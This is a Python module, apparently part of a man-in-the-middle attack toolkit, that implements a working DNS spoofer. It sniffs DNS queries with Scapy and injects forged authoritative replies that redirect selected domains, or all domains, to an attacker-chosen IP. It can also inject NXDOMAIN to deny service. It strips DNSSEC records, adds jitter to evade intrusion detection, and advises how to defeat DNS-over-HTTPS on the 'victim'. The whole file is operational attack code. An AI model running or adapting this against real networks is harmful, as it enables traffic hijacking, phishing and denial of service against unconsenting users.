"""DNS response injection — domain hijacking, spoof-all, rules file, NXDOMAIN."""

from __future__ import annotations

import asyncio
import fnmatch
import random
import re
import time
from pathlib import Path
from typing import Dict, Optional, List, TYPE_CHECKING

from rich.console import Console
from rich.table import Table
from rich import box

if TYPE_CHECKING:
    from core.session import Session

console = Console()

DNS_TTL = 60          # seconds — low TTL prevents long-term caching
DNSSEC_BYPASS = True  # strip RRSIG records from forged responses


class DNSSpoofer:
    """
    Async DNS response injector.

    Modes:
    - selective       : only spoof configured domains
    - spoof_all       : redirect every DNS query to fake_ip
    - rules_file      : load domain→IP mappings from rules/spoof_rules.txt
    - nxdomain        : inject NXDOMAIN for configured domains (DoS)

    Features:
    - Wildcard matching (*.google.com)
    - Per-domain fake IP from rules dict
    - Transaction ID matching for valid forged responses
    - DNSSEC bypass: strip RRSIG records
    - DoH detection warning (can't spoof DNS-over-HTTPS)
    - Live query log via session.add_dns_entry()
    """

    def __init__(self, session: "Session") -> None:
        self.session = session
        self._stop_event = asyncio.Event()
        self._sniffer = None
        self._loop: Optional[asyncio.AbstractEventLoop] = None
        self._packet_queue: asyncio.Queue = asyncio.Queue()

    # ── Public API ─────────────────────────────────────────────────────────

    async def start(self) -> None:
        """Start DNS interception. Runs until stop() is called."""
        from scapy.all import AsyncSniffer

        self._loop = asyncio.get_event_loop()
        if "dns_spoof" not in self.session.attacks_run:
            self.session.attacks_run.append("dns_spoof")

        self._load_rules()

        console.print(f"\n  [bold cyan]DNS Spoofer[/bold cyan] — mode=[yellow]{self.session.dns_mode}[/yellow]")
        console.print(f"  Fake IP:  [white]{self.session.fake_ip}[/white]")
        console.print(f"  Rules:    [white]{len(self.session.dns_rules)}[/white] domain mappings")
        console.print(f"  Iface:    [white]{self.session.iface}[/white]\n")

        bpf = f"udp port 53"
        if self.session.target_ip:
            bpf += f" and host {self.session.target_ip}"

        self._sniffer = AsyncSniffer(
            iface=self.session.iface or None,
            filter=bpf,
            prn=self._packet_callback,
            store=False,
        )
        self._sniffer.start()
        console.print("  [green]✓ DNS sniffer running[/green]")

        await self._check_doh_warning()

        try:
            while not self._stop_event.is_set():
                try:
                    pkt = await asyncio.wait_for(self._packet_queue.get(), timeout=0.5)
                    await self._handle_dns_packet(pkt)
                except asyncio.TimeoutError:
                    pass
        finally:
            if self._sniffer and self._sniffer.running:
                self._sniffer.stop()

    async def stop(self) -> None:
        """Stop DNS interception."""
        self._stop_event.set()

    # ── Rule Loading ───────────────────────────────────────────────────────

    def _load_rules(self) -> None:
        """
        Populate session.dns_rules from session.spoof_domains or rules file.
        """
        s = self.session

        if s.dns_mode == "rules_file":
            rules_path = Path(__file__).parent.parent / "rules" / "spoof_rules.txt"
            self._load_rules_file(str(rules_path))
        elif s.spoof_domains:
            for domain in s.spoof_domains:
                s.dns_rules[domain.strip()] = s.fake_ip
        elif not s.dns_rules:
            if s.fake_ip:
                s.dns_rules["*"] = s.fake_ip

    def _load_rules_file(self, path: str) -> None:
        """Parse a rules file (format: domain  fake_ip  [#comment])."""
        try:
            with open(path, encoding="utf-8") as f:
                for line in f:
                    line = line.strip()
                    if not line or line.startswith("#"):
                        continue
                    parts = line.split()
                    if len(parts) >= 2:
                        domain, fake_ip = parts[0], parts[1]
                        self.session.dns_rules[domain] = fake_ip
            console.print(f"  [green]✓ Loaded {len(self.session.dns_rules)} rules from file[/green]")
        except FileNotFoundError:
            console.print(f"  [yellow]Rules file not found: {path}[/yellow]")

    # ── Packet Handling ────────────────────────────────────────────────────

    def _packet_callback(self, pkt) -> None:
        """Called from Scapy's thread — push packet to asyncio queue."""
        if self._loop is None:
            return
        asyncio.run_coroutine_threadsafe(
            self._packet_queue.put(pkt), self._loop
        )

    async def _handle_dns_packet(self, pkt) -> None:
        """Process a single DNS query packet."""
        try:
            from scapy.all import DNS, DNSQR, DNSRR, UDP, IP, Ether, send

            if not (pkt.haslayer(DNS) and pkt.haslayer(DNSQR)):
                return

            dns_layer = pkt[DNS]
            if dns_layer.qr != 0:  # skip responses, process queries only
                return

            query = dns_layer.qd
            if not query:
                return

            domain = query.qname.decode(errors="replace").rstrip(".")
            qtype  = query.qtype
            qtype_s = {1: "A", 28: "AAAA", 15: "MX", 6: "SOA", 255: "ANY"}.get(qtype, str(qtype))

            self.session.stats.dns_intercepted += 1

            fake_ip = self._resolve_fake_ip(domain)

            if fake_ip is None and self.session.dns_mode != "nxdomain":
                return  # not a spoofed domain

            # Optional timing jitter to evade rate-based IDS
            jitter = self.session.timing_jitter
            if jitter > 0:
                await asyncio.sleep(random.uniform(0, jitter * 0.1))

            # Build forged response
            loop = asyncio.get_event_loop()
            await loop.run_in_executor(
                None, self._send_forged_response, pkt, domain, qtype_s, fake_ip
            )

            self.session.add_dns_entry(domain, qtype_s, fake_ip or "NXDOMAIN")
            self.session.stats.dns_forged += 1
            console.print(
                f"  [bold green][DNS][/bold green] {domain} ({qtype_s}) → "
                f"[yellow]{fake_ip or 'NXDOMAIN'}[/yellow]"
            )

        except Exception as e:
            console.print(f"  [dim red]DNS handler error: {e}[/dim red]")

    def _resolve_fake_ip(self, domain: str) -> Optional[str]:
        """
        Find the fake IP for a domain using wildcard matching.

        Returns None if domain is not in spoof list and spoof_all is False.
        """
        s = self.session

        if s.spoof_all:
            return s.fake_ip or "127.0.0.1"

        # Exact match
        if domain in s.dns_rules:
            return s.dns_rules[domain]

        # Wildcard match (*.google.com matches maps.google.com)
        for pattern, fake_ip in s.dns_rules.items():
            if fnmatch.fnmatch(domain, pattern):
                return fake_ip

        return None

    def _send_forged_response(
        self, pkt, domain: str, qtype_s: str, fake_ip: Optional[str]
    ) -> None:
        """Build and inject a forged DNS response (runs in executor)."""
        try:
            from scapy.all import DNS, DNSQR, DNSRR, UDP, IP, Ether, send

            s = self.session
            dns_in = pkt[DNS]

            if fake_ip:
                answer = DNSRR(
                    rrname=domain + ".",
                    type="A",
                    ttl=DNS_TTL,
                    rdata=fake_ip,
                )
                rcode = 0
                ancount = 1
            else:
                # NXDOMAIN — no answer records
                answer = None
                rcode = 3
                ancount = 0

            dns_response = DNS(
                id=dns_in.id,
                qr=1,       # response
                aa=1,       # authoritative
                qd=dns_in.qd,
                an=answer,
                ancount=ancount,
                rcode=rcode,
            )

            if DNSSEC_BYPASS and hasattr(dns_response, "ar"):
                dns_response.ar = None

            response_pkt = (
                IP(dst=pkt[IP].src, src=pkt[IP].dst)
                / UDP(dport=pkt[UDP].sport, sport=53)
                / dns_response
            )
            send(response_pkt, iface=s.iface, verbose=False)

        except Exception as e:
            console.print(f"  [dim]DNS forge error: {e}[/dim]")

    # ── DoH Detection ──────────────────────────────────────────────────────

    async def _check_doh_warning(self) -> None:
        """Warn if DNS-over-HTTPS is likely active (can't be spoofed by this module)."""
        import platform
        if platform.system() != "Linux":
            return
        try:
            from scapy.all import AsyncSniffer
            doh_detected = [False]

            def _doh_check(pkt):
                try:
                    from scapy.all import TCP
                    if pkt.haslayer(TCP):
                        if pkt[TCP].dport == 443:
                            dport_ip = pkt.sprintf("%IP.dst%")
                            if dport_ip in ("8.8.8.8", "1.1.1.1", "9.9.9.9"):
                                doh_detected[0] = True
                except Exception:
                    pass

            sniffer = AsyncSniffer(
                iface=self.session.iface or None,
                filter="tcp port 443",
                prn=_doh_check,
                store=False,
                timeout=3,
            )
            sniffer.start()
            await asyncio.sleep(3)
            try:
                sniffer.stop()
            except Exception:
                pass

            if doh_detected[0]:
                console.print(
                    "  [bold yellow]⚠ DNS-over-HTTPS (DoH) traffic detected![/bold yellow]\n"
                    "  [dim]DoH bypasses this DNS spoofer. Use ssl_strip to intercept "
                    "DoH traffic, or configure the victim to disable DoH.[/dim]"
                )
        except Exception:
            pass


# ── Rules file helpers ─────────────────────────────────────────────────────

def load_spoof_rules(path: str) -> Dict[str, str]:
    """Load a spoof rules file into a domain→IP dict."""
    rules: Dict[str, str] = {}
    try:
        with open(path, encoding="utf-8") as f:
            for line in f:
                line = line.strip()
                if not line or line.startswith("#"):
                    continue
                parts = line.split()
                if len(parts) >= 2:
                    rules[parts[0]] = parts[1]
    except FileNotFoundError:
        pass
    return rules


if __name__ == "__main__":
    import sys
    from core.session import new_session

    s = new_session()
    s.iface    = sys.argv[1] if len(sys.argv) > 1 else "eth0"
    s.fake_ip  = sys.argv[2] if len(sys.argv) > 2 else "10.0.0.100"
    s.dns_mode = "spoof_all"
    s.spoof_all = True

    spoofer = DNSSpoofer(s)
    try:
        asyncio.run(spoofer.start())
    except KeyboardInterrupt:
        print("\nStopped.")
